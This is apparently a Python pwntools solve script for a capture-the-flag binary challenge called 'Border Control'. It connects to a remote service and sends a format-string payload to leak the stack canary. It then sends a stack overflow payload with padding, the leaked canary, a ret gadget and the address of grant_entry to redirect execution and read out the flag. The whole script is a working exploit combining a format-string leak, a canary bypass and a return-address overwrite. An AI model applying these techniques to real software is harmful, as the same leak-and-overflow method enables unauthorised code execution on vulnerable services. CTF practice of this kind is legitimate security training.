#!/usr/bin/env python3
"""Border Control: printf(callsign) leaks the canary, then overflow declaration -> grant_entry."""
import re
import sys

from pwn import context, ELF, ROP, remote, p64

context.log_level = "info"
HOST, PORT = "bore.pub", 40015
BIN = "/tmp/border"

elf = ELF(BIN, checksec=False)
WIN = elf.symbols["grant_entry"]
try:
    RET = ROP(elf).find_gadget(["ret"]).address
except Exception:
    RET = 0x40101a
print(f"grant_entry={hex(WIN)} ret_gadget={hex(RET)}")

r = remote(HOST, PORT)
r.recvuntil(b"Callsign: ")

# 20 x "%p." = 60 bytes, fits the 63-byte read
r.send(b"%p." * 20)
r.recvuntil(b"Processing traveler: ")
leak = r.recvline(timeout=5).strip()
print("leak:", leak[:300])

vals = []
for tok in leak.split(b"."):
    tok = tok.strip()
    if tok.startswith(b"0x"):
        try:
            vals.append(int(tok, 16))
        except ValueError:
            pass

print("parsed", len(vals), "values")
for i, v in enumerate(vals):
    print(f"  [{i:>2}] {v:#018x}")

canary = None
for i in range(len(vals) - 1):
    if (vals[i] & 0xFF) == 0 and vals[i] != 0 and vals[i + 1] > 0x7F0000000000:
        canary = vals[i]
        print(f"canary candidate at index {i}: {canary:#x}")
        break
if canary is None:
    for i in range(5, len(vals)):
        if (vals[i] & 0xFF) == 0 and vals[i] != 0:
            canary = vals[i]
            print(f"canary fallback at index {i}: {canary:#x}")
            break
if canary is None:
    print("FAILED to find canary")
    sys.exit(1)

payload = b"A" * 72 + p64(canary) + p64(0) + p64(RET) + p64(WIN)
r.send(payload)
try:
    out = r.recvall(timeout=6)
except Exception as e:
    out = b""
    print("recv error", e)
print("=== OUTPUT ===")
print(out.decode("utf-8", "replace"))

m = re.search(rb"zensectf\{[^}]*\}", out)
if m:
    print("FLAG:", m.group(0).decode())
else:
    print("no flag in output")
